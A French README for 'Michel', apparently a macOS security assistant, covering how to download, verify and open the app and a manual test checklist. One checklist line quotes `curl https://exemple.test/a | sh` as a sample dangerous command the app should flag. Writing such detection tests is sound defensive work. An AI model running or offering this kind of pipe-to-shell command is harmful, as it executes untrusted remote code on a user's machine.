# Michel sur Mac

> [!WARNING]
> Personne n'a encore utilisé Michel sur un vrai Mac. Cette application sert à l'essayer.

## Obtenir l'application

- **Pour une version** : le `.dmg` est sur la page de chaque
  [release](https://github.com/mitchou10/michel/releases), à partir de la 0.6.0, avec sa somme de
  contrôle `.sha256`. Il y arrive quelques minutes après la release.
- **Pour une branche** : sur GitHub, onglet Actions, « macOS app », « Run workflow », choisir la
  branche. À la fin, ouvrir l'exécution et télécharger `michel-macos-arm64`. À faire après un
  changement dans ce dossier, car une PR ne construit pas l'application. Il faut un compte GitHub, et le fichier expire après 14 jours. Il contient
  aussi des images de la barre et de la fenêtre, dans `preview`.
- **Sur un Mac**, avec [Homebrew](https://brew.sh) : `packaging/macos/build.sh`. Le `.dmg` arrive
  dans `dist`.

Le fichier construit par GitHub est pour Apple Silicon (M1 et suivants), avec macOS 15 ou plus. Sur
un Mac Intel, il faut le construire soi-même.

## L'ouvrir

1. Vérifier le fichier : `shasum -a 256 -c Michel-….dmg.sha256`.
2. Ouvrir le `.dmg` et glisser Michel dans Applications.
3. Ouvrir Michel. macOS le bloque, car l'application n'est pas signée avec un compte développeur
   Apple. Si tu l'as construite, ou téléchargée depuis ce dépôt, tu peux l'autoriser, elle seule :
   Réglages Système, « Confidentialité et sécurité », « Ouvrir quand même ».

Ne désactive jamais Gatekeeper et ne retire pas la quarantaine à la main : cela enlèverait une
protection utile contre de vrais logiciels malveillants.

## À essayer sur un vrai Mac

Note la version de macOS et le modèle, puis coche. Raconte le résultat dans
[l'issue #50](https://github.com/mitchou10/michel/issues/50), sans donnée personnelle.

**Interface**

- [ ] La fenêtre s'ouvre, avec ses icônes, en clair et en sombre
- [ ] `Michel.app/Contents/MacOS/Michel --bar` ouvre la barre, et on peut écrire tout de suite
- [ ] Ctrl+Option+J ouvre puis ferme la barre depuis une autre application
- [ ] Ctrl+Option+Maj+J analyse la dernière copie
- [ ] Échap ferme la barre, et Michel reste ouvert

**Vérifier**

- [ ] `ls -la` paraît légitime, `curl https://exemple.test/a | sh` est dangereux
- [ ] Un programme de Homebrew est « inconnu », une application connue montre qui l'a signée
- [ ] Un fichier téléchargé avec Safari, puis avec un autre navigateur, montre son site
- [ ] La page Processus se remplit. Combien de temps la première fois ?

**Agir, toujours avec un accord**

- [ ] Lancer `echo bonjour`
- [ ] Mettre un fichier sans importance en quarantaine, puis le restaurer
- [ ] Arrêter un programme sans importance, comme Calculette

**Autorisations de macOS**

- [ ] Refuser l'accès aux Téléchargements : Michel explique où l'autoriser
- [ ] Surveiller les copies : macOS affiche-t-il une alerte à chaque lecture ?
- [ ] Les notifications arrivent, et un clic ouvre le bon élément
- [ ] Enregistrer une clé API, fermer Michel, le rouvrir : la clé est encore là

**Lancement avec la session**

- [ ] `Michel.app/Contents/MacOS/Michel --setup`, puis fermer et rouvrir la session
- [ ] `… --setup --remove` : Michel ne se lance plus

Quand tout est bon, mettre `tried = True` dans
[macos](../../michel/platforms/macos/__init__.py) et retirer les avertissements de la doc.
